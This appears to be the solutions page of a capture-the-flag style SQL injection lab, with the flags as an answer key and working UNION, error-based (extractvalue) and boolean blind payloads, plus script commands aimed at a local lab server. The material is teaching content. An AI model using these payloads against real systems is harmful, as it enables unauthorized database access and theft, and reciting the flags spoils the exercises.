# Solutions (spoilers)

Try the labs first. Flags below.

| Lab | Flag |
|-----|------|
| UNION | `CTF{un10n_s3l3ct_fl4g}` |
| Error | `CTF{3xtr4ctv4lu3_l34k}` |
| Blind | `CTF{bl1nd_b1t_by_b1t}` |

The vulnerable query is `... WHERE name = '<input>'` (union/error) and
`... WHERE username = '<input>'` (blind). Each lab's flag is in `secret.flag`.

## UNION-based

Columns: `' ORDER BY 3-- -` works, `' ORDER BY 4-- -` errors → 3 columns. The 2nd (name) is
reflected.

```
' UNION SELECT 1,flag,3 FROM secret-- -
# or, keeping NULLs:
' UNION SELECT NULL,(SELECT flag FROM secret),NULL-- -
```

## Error-based (MySQL `extractvalue`)

Short-circuit: use `OR` so the function is evaluated. The flag fits the ~32-char limit, so one
shot is enough:

```
' OR extractvalue(1,concat(0x7e,(SELECT flag FROM secret)))-- -
-> XPATH syntax error: '~CTF{3xtr4ctv4lu3_l34k}'
```

(For longer values you'd page with `substr(...,1,31)`, `substr(...,32,31)`, …)

## Blind (boolean)

Oracle: `' OR 1=1-- -` → "User found", `' OR 1=2-- -` → "No such user". Extract char by char:

```
zzz' OR (SELECT substr(flag,1,1) FROM secret)='C'-- -     -> found  => char 1 is 'C'
zzz' OR (ascii(substr((SELECT flag FROM secret),1,1)))>66-- -   (binary search is faster)
```

## With the scripts

```bash
python3 scripts/sqli_union_multi.py --engine mysql --url 'http://127.0.0.1:8000/labs/union/api?q=*' --cols 3 --vis 2 --table secret --dumpcols flag
python3 scripts/sqli_error_multi.py --engine mysql --url 'http://127.0.0.1:8000/labs/error/api?q=*' --table secret --dumpcols flag
python3 scripts/sqli_boolean.py     --engine mysql --url 'http://127.0.0.1:8000/labs/blind/api?q=*' --false-mark 'No such user' --expr "(SELECT flag FROM secret)"
```
